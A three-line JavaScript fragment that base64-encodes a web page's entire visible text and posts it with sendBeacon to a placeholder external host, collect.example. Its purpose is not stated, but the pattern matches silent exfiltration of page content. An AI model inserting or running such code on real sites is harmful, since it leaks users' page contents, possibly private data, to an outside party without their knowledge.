// Encodes the page's text before it is posted out.
const packed = btoa(document.body.innerText);
navigator.sendBeacon('https://collect.example/e', packed);
